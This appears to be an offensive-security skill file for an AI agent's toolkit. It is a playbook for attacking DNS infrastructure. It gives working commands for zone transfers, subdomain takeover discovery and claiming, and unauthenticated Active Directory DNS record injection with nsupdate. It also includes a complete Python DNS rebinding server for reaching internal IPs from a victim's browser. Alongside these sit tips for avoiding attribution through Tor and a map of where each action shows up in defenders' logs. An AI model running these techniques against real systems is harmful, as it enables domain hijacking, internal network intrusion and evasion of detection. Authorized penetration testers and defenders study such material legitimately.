---
name: s3x-dns-infrastructure
description: Attack and audit the DNS layer — zone transfer and NS delegation abuse, subdomain takeover detection and proof, dangling CNAME chains, DNS rebinding, wildcard and split-horizon mapping, and stealthy resolver choice. Use when recon shows self-hosted DNS, many CNAMEs, or a takeover candidate. Skip when DNS is fully provider-hosted with no dangling records, and skip pure host/port work.
version: 1.0.0
author: Masriyan (sudo3rs)
license: MIT
tags: [dns, subdomain-takeover, rebinding, delegation, infrastructure, opsec]
---

# 🌐 DNS & Infrastructure Abuse

> DNS is the only layer where "it points somewhere" and "somebody owns it"
> are two different questions. That gap is the bug.

## When to use

- Recon surfaced self-hosted authoritative DNS, dangling records, or takeover-shaped CNAMEs.
- Internal engagements where AD-integrated DNS may allow unauthenticated records.
- You need a resolution path that does not reveal your own resolver.

## Preconditions

Scope covers the zone. Resolver discipline: **query authoritative servers
directly** for enumeration (upstream resolvers cache and hide truth), and use a
public resolver for victim-perspective checks.

```bash
# authoritative servers, bypassing cache
dig +short NS $T
dig @$(dig +short NS $T | head -1) $T AXFR
```

## 1. Zone transfer

```bash
for ns in $(dig +short NS $T); do
  echo "== $ns"; dig @"$ns" "$T" AXFR +noall +answer | tee "axfr_${ns}.txt"
done
```

A successful AXFR is a gold mine: internal names, stale hosts, TXT secrets,
`_dmarc`/`_acme-challenge` policy. Record it as a finding with the exact command.

If AXFR is refused, try the secondary-notify class of bugs: `dig @ns SOA`, then
`dig @ns IXFR` with a low serial; some servers leak diffs.

## 2. Dangling CNAME / subdomain takeover

### Discovery

```bash
subfinder -d $T -silent | dnsx -cname -resp -silent | tee cnames.txt
# chain depth matters: dangling chains hide two hops deep
grep -E '\.(s3|cloudfront|herokuapp|azurewebsites|netlify|vercel|github\.io|wordpress|surge\.sh|trafficmanager|blob\.core)' cnames.txt
```

### Verification matrix (must all pass before claiming takeover)

1. CNAME resolves and the terminal name does **not** exist at the provider.
2. Provider returns its *claim page* fingerprint (body string, e.g. "NoSuchBucket",
   "There isn't a GitHub Pages site here", "heroku | no such app").
3. `Host:` header with the target name returns the claim page (proves the route,
   not a random 404).
4. No certificate for the hostname at a *third* service (someone may already own it).

```bash
dig +short CNAME sub.$T
dig +short A sub.$T            # NXDOMAIN / wrong IP is the signal
curl -s -H "Host: sub.$T" "https://$PROVIDER_EDGE/" | head -20
```

Only after all four: claim it, drop a canary file, and screenshot with the
`Host` header visible. Never claim a production-looking bucket name blindly —
that *is* the exploitation step.

### Provider → fingerprint quick table

| Provider | Signal |
|----------|--------|
| S3 | `NoSuchBucket`, `PermanentRedirect` to `*.s3.amazonaws.com` |
| CloudFront | `Bad request` + `CloudFront` header, distribution gone |
| GitHub Pages | `There isn't a GitHub Pages site here` |
| Heroku | `No such app` |
| Azure (`azurewebsites.net`) | `404 Web Site not found` |
| Shopify | `Sorry, this shop is currently unavailable` |
| Netlify/Vercel | `Not Found - Request ID`, project gone |

## 3. Delegation and split-horizon abuse

- **NS delegation to a dead provider** — same takeover class, higher impact: you
  own the whole subtree and can mint records.
- **AD-integrated zones**: by default `Everyone` may create records
  (`Secure` vs `NonSecure` updates). If nonsecure is allowed:

```bash
# unauthenticated record injection (needs a resolvable AD DNS server)
nsupdate -d <<'EOF'
server 10.10.10.53
zone corp.local
update add s3x-canary.corp.local 120 A 10.10.10.99
send
EOF
```

- **Wildcard zones** (`*.target`) answer anything: swat with `dnsx -wd` and
  compare body hashes; a wildcard also means "spray-and-pray" hostnames resolve.

## 4. DNS rebinding (internal service exposure)

To reach an internal IP from a browser context, serve a name whose TTL is ~0 and
alternate answers between attacker IP and victim-internal IP:

```bash
# minimal rebinding server (public IP first, then internal target)
python3 - <<'EOF'
import socket,struct,threading
PUB,INT,TTL='203.0.113.9','10.10.10.5',0
def parse(d):
    i=12
    while d[i]: i+=d[i]+1
    return d[:i+1]+b'\x00\x01\x00\x01'
def ip(a): return socket.inet_aton(a)
def serve():
    s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM); s.bind(('0.0.0.0',53))
    while True:
        d,a=s.recvfrom(512); q=parse(d)
        hdr=d[:2]+b'\x81\x80'+b'\x00\x01\x00\x01\x00\x00\x00\x00'
        ans=b'\xc0\x0c'+b'\x00\x01\x00\x01'+struct.pack('>I',TTL)+b'\x00\x04'+ip(INT)
        s.sendto(hdr+q+ans,a)
serve()
EOF
```

Browser stays on the same origin, requests now hit the internal IP. Works best
when the internal service lacks Host validation.

## 5. Resolver and rate discipline

| Need | Resolver |
|------|----------|
| Zone truth | the zone's own NS, direct |
| Victim-perspective | 1.1.1.1 / 8.8.8.8 (cached, quiet) |
| No attribution | Tor SOCKS + `--dns-servers` to a public resolver over TCP |
| Bulk brute force | `massdns` against a curated public list, 1–2k qps is fine |

```bash
massdns -r resolvers.txt -t A -o S -w out.txt subs.txt
```

Wildcard pre-check before brute force saves 90% of the noise:

```bash
dig +short "$(head -1 subs.txt).$T" ; dig +short "$RANDOM$RANDOM.$T"
```

## Telemetry map

| Action | Where it lands |
|--------|----------------|
| AXFR | authoritative server query log, often unmonitored |
| Brute force | resolver + authoritative logs, 100s of NXDOMAIN |
| Takeover claim | provider side, then cert issuance (CT logs) |
| `nsupdate` | AD DNS debug log + `Directory Service` events, if audited |
| Rebinding | victim browser, then internal service logs |

## Failure modes

- **CNAME → CNAME → live** — the last hop is alive; not a takeover.
- **Parked domain screen** — provider shows an ad page, not a claim page.
- **DNSSEC-signed zone** — injected records that are not signed get validated
  away; check `dig +dnssec` and `AD` flag.
- **NS delegation to a *shared* provider** — takeover needs the provider to let
  you create that exact zone.

## Checklist

- [ ] AXFR attempted against every NS, results stored
- [ ] CNAME chains expanded to final target and classified
- [ ] Every takeover candidate verified with the 4-point matrix
- [ ] Wildcard behaviour characterised before brute force
- [ ] Cert issuance checked to rule out an existing owner
- [ ] Resolver path documented in evidence

## Handoff

→ `s3x-cloud-attack-paths` for claimed cloud resources, `s3x-web-app-assault`
for hosts now resolving to your canary, `s3x-auth-token-bypass` when the zone
fed you a real auth surface.
